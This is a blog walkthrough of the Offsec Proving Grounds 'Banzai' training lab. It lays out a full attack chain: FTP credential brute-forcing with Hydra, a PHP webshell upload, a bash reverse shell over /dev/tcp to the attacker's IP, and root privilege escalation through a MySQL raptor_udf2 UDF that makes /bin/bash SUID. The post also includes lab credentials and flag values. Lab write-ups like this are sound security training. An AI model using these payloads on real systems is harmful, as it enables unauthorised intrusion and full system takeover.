---
layout: post
title: "Offsec Proving Grounds - Banzai Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-23
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, ftp-anon, ftp-bruteforce, php-webshell, mysql-udf]
img: ":2025-12-23-banzai/Pasted-image-20251223142202.png"
image_viewer_on: true
image_lazy_loader_on: true
---

IP: 192.168.197.56
Kali: 192.168.45.191

local.txt flag: 0cc02b0ef49f2b015ce36cb7222fb291
proof.txt flag: 68253bb2d75b03f5faff87516b564b41

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Weak FTP credentials | FTP (port 21) | Access to web root |
| PHP webshell upload | HTTP (port 8295) | RCE as www-data |
| MySQL root credentials in config.php | MySQL (port 3306) | DB access as root |
| MySQL UDF injection (raptor_udf2) | MySQL running as root | SUID bash → root |

## Findings

**Attack chain:**

1. Nmap → ports 21 (FTP), 8295 (HTTP), 3306 (MySQL)
2. Hydra FTP brute-force → `admin:admin`
3. FTP root = web server document root (port 8295)
4. Uploaded PHP webshell via FTP → RCE as www-data
5. Found `/var/www/config.php` → MySQL root creds: `root:EscalateRaftHubris123`
6. MySQL running as root + raptor_udf2.so pre-staged in `/var/www/`
7. Compiled .so, loaded into MySQL plugin dir via `INTO DUMPFILE`, created `do_system` UDF
8. `do_system('chmod +s /bin/bash')` → `bash -p` → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsFTPd 3.0.3 |
| 8295 | HTTP | Apache (web root) |
| 3306 | MySQL | MySQL 5.7.30 (running as root) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### Username Generation

Harvested names from the website (staff page):

```
Walter White - CEO
Sarah Jhinson - Product Manager
William Anderson - CTO
Amanda Jepson - Accountant
```

Generated username list:

```bash
username-anarchy -i names.txt > users.txt
```

### FTP Brute-force

```bash
hydra -L users.txt -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/best110.txt ftp://192.168.197.56 -t 4
# [21][ftp] host: 192.168.197.56   login: admin   password: admin
```

### FTP Enumeration

```bash
ftp 192.168.197.56
# username: admin / password: admin
# passive mode off (passive command)
```

FTP root contained the web server document root:

- `index.php`, `contactform/`, `css/`, `img/`, `js/`, `lib/`

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| admin | `admin` | FTP hydra brute-force |
| root (MySQL) | `EscalateRaftHubris123` | /var/www/config.php |

---

## Initial Foothold

### PHP Webshell via FTP Upload

I created a simple PHP webshell and uploaded it via FTP to the contactform directory:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

```bash
ftp> put shell.php
```

Confirmed RCE:

```bash
curl http://192.168.197.56:8295/contactform/shell.php?cmd=id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Triggered reverse shell:

```bash
curl "http://192.168.197.56:8295/contactform/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.191/8080+0>%261'"
```

Shell returned as `www-data`.

---

## Privilege Escalation

### MySQL UDF Injection → SUID bash

Found MySQL credentials in `/var/www/config.php`:

```php
define('DBUSER', 'root');
define('DBPASS', 'EscalateRaftHubris123');
```

MySQL 5.7.30 was running as root. The `raptor_udf2.c` source was pre-staged in `/var/www/`. I compiled it:

```bash
gcc -g -c raptor_udf2.c
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```

Connected to MySQL and loaded the UDF:

```bash
mysql -u root -pEscalateRaftHubris123
```

```sql
use mysql;
create table foo(line blob);
insert into foo values(load_file('/var/www/raptor_udf2.so'));
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
select do_system('chmod +s /bin/bash');
```

Escalated to root:

```bash
bash -p
# bash-4.4# whoami
# root
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
